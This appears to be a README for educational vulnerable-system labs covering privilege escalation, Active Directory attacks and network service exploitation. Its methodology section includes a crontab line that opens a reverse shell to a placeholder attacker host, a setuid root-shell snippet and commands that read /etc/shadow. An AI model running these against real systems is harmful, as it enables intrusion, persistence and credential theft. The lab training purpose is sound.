# 🖥️ System Security Labs - Operating System & Network Testing

[![Educational Purpose](https://img.shields.io/badge/Purpose-Educational-blue.svg)](../../README.md)
[![System Security](https://img.shields.io/badge/Focus-System%20Security-red.svg)](../README.md)
[![Docker Ready](https://img.shields.io/badge/Platform-Docker-2496ED.svg)](https://docker.com/)

## 🎓 **EDUCATIONAL DISCLAIMER**

> **⚠️ CRITICAL SECURITY NOTICE ⚠️**
> 
> These system security labs contain **INTENTIONALLY VULNERABLE** operating systems and network services designed **EXCLUSIVELY** for:
> - **Educational system security** training and research
> - **Privilege escalation** technique learning
> - **Network service** exploitation practice
> - **Post-exploitation** methodology development
> - **System hardening** understanding

## 🚨 **MANDATORY ISOLATION REQUIREMENTS**

### **CRITICAL ISOLATION**
- ✅ **Completely isolated** lab environment
- ✅ **No production network** connectivity
- ✅ **Dedicated lab hardware** or VMs
- ✅ **Network segmentation** with firewalls
- ✅ **Regular environment** reset and cleanup

### **STRICTLY PROHIBITED**
- ❌ **Production system** deployment
- ❌ **Corporate network** integration
- ❌ **Internet-facing** vulnerable services
- ❌ **Persistent access** to real systems

## 🔧 **Available System Security Labs**

### 🐧 [**Linux Privilege Escalation**](./linux-privilege-esc/)
Comprehensive Linux privilege escalation training environments.

**Escalation Vectors:**
```
Kernel Exploits:
- CVE-based privilege escalation
- Local root exploits
- Container escape scenarios
- Dirty COW and similar vulnerabilities

SUID/SGID Binaries:
- Misconfigured SUID programs
- Custom SUID binary exploitation
- Path manipulation attacks
- Library hijacking scenarios

Service Exploitation:
- Cron job misconfigurations
- Service account abuse
- Systemd service exploitation
- Docker socket abuse

Configuration Weaknesses:
- Sudo misconfigurations
- World-writable files
- Weak file permissions
- Password reuse and weak passwords
```

**Learning Scenarios:**
- **Basic Labs**: Simple SUID and sudo misconfigurations
- **Intermediate Labs**: Service exploitation and cron abuse
- **Advanced Labs**: Kernel exploits and container escapes

### 🪟 [**Windows Vulnerabilities**](./windows-vulns/)
Windows-specific vulnerability testing and exploitation.

**Windows Attack Vectors:**
```
Privilege Escalation:
- Token impersonation attacks
- Service account exploitation
- Registry and file permission abuse
- Windows privilege escalation exploits

Active Directory:
- Kerberoasting attacks
- ASREPRoasting vulnerabilities
- Golden and Silver ticket attacks
- DCSync and DCShadow techniques

Service Exploitation:
- Windows service misconfigurations
- DLL hijacking scenarios
- Named pipe impersonation
- COM object exploitation

Post-Exploitation:
- Credential dumping (LSASS)
- Registry persistence mechanisms
- WMI-based persistence
- Scheduled task abuse
```

**Lab Environments:**
- **Windows Server 2019** - Domain controller scenarios
- **Windows 10** - Workstation privilege escalation
- **Mixed Environments** - Domain trust exploitation

### 🌐 [**Network Services**](./network-services/)
Vulnerable network service exploitation scenarios.

**Vulnerable Services:**
```
File Transfer Services:
- FTP anonymous access and exploits
- TFTP misconfigurations
- SMB/CIFS exploitation
- NFS share vulnerabilities

Database Services:
- MySQL privilege escalation
- PostgreSQL command execution
- MSSQL xp_cmdshell abuse
- MongoDB injection attacks

Remote Access Services:
- SSH weak configurations
- Telnet brute force scenarios
- RDP vulnerabilities and abuse
- VNC password cracking

Web Services:
- Apache/Nginx misconfigurations
- Tomcat manager exploitation
- IIS vulnerability scenarios
- WebDAV abuse and exploitation
```

## 🛠️ **Lab Deployment Examples**

### **Linux Privilege Escalation Lab:**
```bash
cd system-security/linux-privilege-esc
docker-compose up -d

# Access lab environment
docker exec -it linux-privesc-lab /bin/bash

# Start as low-privilege user
su - student  # password: student123
```

### **Windows Vulnerability Lab:**
```bash
cd system-security/windows-vulns
docker-compose up -d

# RDP access to Windows container
xfreerdp /v:localhost:3389 /u:student /p:Student123!
```

### **Network Services Lab:**
```bash
cd system-security/network-services
docker-compose up -d

# Scan for vulnerable services
nmap -sV -sC localhost -p 21-8080
```

## 📚 **System Security Methodology**

### **Phase 1: System Reconnaissance**
```bash
# System information gathering
uname -a                    # Kernel version
cat /etc/os-release        # OS information
whoami && id               # Current user and groups
ps aux                     # Running processes

# Network enumeration
netstat -tulpn             # Listening services
ss -tulpn                  # Alternative to netstat
cat /etc/hosts            # Host file entries
```

### **Phase 2: Privilege Assessment**
```bash
# Permission analysis
sudo -l                    # Sudo permissions
find / -perm -4000 2>/dev/null  # SUID binaries
find / -perm -2000 2>/dev/null  # SGID binaries
getcap -r / 2>/dev/null    # File capabilities

# Configuration analysis
cat /etc/passwd           # User accounts
cat /etc/group            # Group memberships
cat /etc/crontab          # Scheduled tasks
systemctl list-units     # Systemd services
```

### **Phase 3: Exploitation Development**
```bash
# Example: SUID binary exploitation
# Find SUID binary with vulnerabilities
ls -la /usr/bin/vulnerable-binary

# Analyze binary behavior
strings /usr/bin/vulnerable-binary
ltrace /usr/bin/vulnerable-binary

# Develop exploit
echo 'int main() { setuid(0); system("/bin/bash"); }' > /tmp/exploit.c
gcc -o /tmp/exploit /tmp/exploit.c
```

### **Phase 4: Post-Exploitation**
```bash
# Persistence mechanisms
echo '* * * * * root /bin/bash -c "bash -i >& /dev/tcp/attacker-ip/4444 0>&1"' >> /etc/crontab

# Credential harvesting
cat /etc/shadow           # Password hashes
history                   # Command history
find / -name "*.log" 2>/dev/null  # Log files
```

## 🎯 **Common Privilege Escalation Techniques**

### **Linux Escalation Methods:**
```bash
# Automated enumeration tools
./linpeas.sh              # Linux Privilege Escalation Awesome Script
./linenum.sh              # Linux enumeration script
python3 linuxprivchecker.py  # Python-based checker

# Manual enumeration
find / -name "*.conf" 2>/dev/null | grep -E "(apache|nginx|mysql)"
find /home -name "*.txt" -o -name "*.bak" 2>/dev/null
grep -r "password" /etc/ 2>/dev/null
```

### **Windows Escalation Methods:**
```powershell
# PowerShell enumeration
Get-Service | Where-Object {$_.Status -eq "Running"}
Get-Process | Select-Object ProcessName, Id, SessionId
Get-ChildItem C:\ -Recurse -Include *.txt,*.xml,*.config

# Automated tools
.\winPEAS.exe            # Windows Privilege Escalation Awesome Script
.\PowerUp.ps1; Invoke-AllChecks  # PowerSploit module
.\Seatbelt.exe -group=all  # C# enumeration tool
```

## 🔍 **Security Testing Tools**

### **Linux Security Tools:**
```bash
# Installation (Kali Linux)
apt update && apt install -y \
    linpeas \
    linux-exploit-suggester \
    unix-privesc-check \
    pspy

# Custom enumeration scripts
wget https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh
chmod +x linpeas.sh
```

### **Windows Security Tools:**
```powershell
# PowerShell modules
Install-Module -Name PowerSploit -Force
Import-Module PowerSploit

# Binary tools download
Invoke-WebRequest -Uri "https://github.com/carlospolop/PEASS-ng/releases/latest/download/winPEAS.exe" -OutFile "winPEAS.exe"
```

### **Network Service Testing:**
```bash
# Service enumeration
nmap -sV -sC target-ip
enum4linux target-ip
smbclient -L //target-ip
showmount -e target-ip

# Service exploitation
searchsploit ssh 7.4        # Search for exploits
msfconsole                   # Metasploit for exploitation
```

## 📊 **Lab Progression Framework**

### **Beginner Labs (Week 1-2):**
```
Skills to Develop:
[ ] Basic Linux command line proficiency
[ ] Understanding file permissions
[ ] Simple SUID binary identification
[ ] Basic network service enumeration

Challenges:
- Find and exploit simple SUID binaries
- Identify misconfigured sudo permissions
- Basic password cracking scenarios
- Simple service exploitation
```

### **Intermediate Labs (Week 3-4):**
```
Skills to Develop:
[ ] Advanced enumeration techniques
[ ] Service exploitation methodologies
[ ] Basic exploit development
[ ] Post-exploitation persistence

Challenges:
- Cron job abuse scenarios
- Service account exploitation
- Buffer overflow basics
- Network pivoting fundamentals
```

### **Advanced Labs (Week 5-6):**
```
Skills to Develop:
[ ] Kernel exploitation techniques
[ ] Advanced persistence mechanisms
[ ] Container escape methodologies
[ ] Active Directory exploitation

Challenges:
- CVE-based kernel exploits
- Docker container escapes
- Kerberos attack scenarios
- Advanced post-exploitation
```

## ⚖️ **Ethical Guidelines & Safety**

### **Lab Safety Protocols:**
```
Network Isolation:
- Dedicated lab environment with no external connectivity
- Properly configured firewall rules
- Regular security updates for host systems
- Monitoring of lab environment access

Data Protection:
- No real production data in lab environments
- Synthetic test data for all scenarios
- Proper cleanup after lab sessions
- Secure disposal of lab artifacts

Learning Ethics:
- Educational purpose documentation
- Responsible vulnerability disclosure
- Knowledge sharing with security community
- Professional development focus
```

## 📞 **Support & Resources**

### **Lab Support:**
- 📧 **Technical Issues**: [system-labs@yourdomain.com]
- 🎓 **Learning Guidance**: System security methodology
- 🔒 **Safety Protocols**: Lab isolation and security
- 📚 **Documentation**: Detailed exploitation guides

### **Educational Resources:**
- 🏆 **OSCP Preparation** - Offensive Security certification
- 🎯 **PNPT** - Practical Network Penetration Tester
- 🛡️ **GCPN** - GIAC Certified Penetration Tester
- 🔍 **CEH** - Certified Ethical Hacker system modules

---

> **Remember**: System security is the foundation of all cybersecurity. Understanding how systems can be compromised helps build stronger defenses and better security architectures.

**Master the System, Secure the Infrastructure! 🖥️**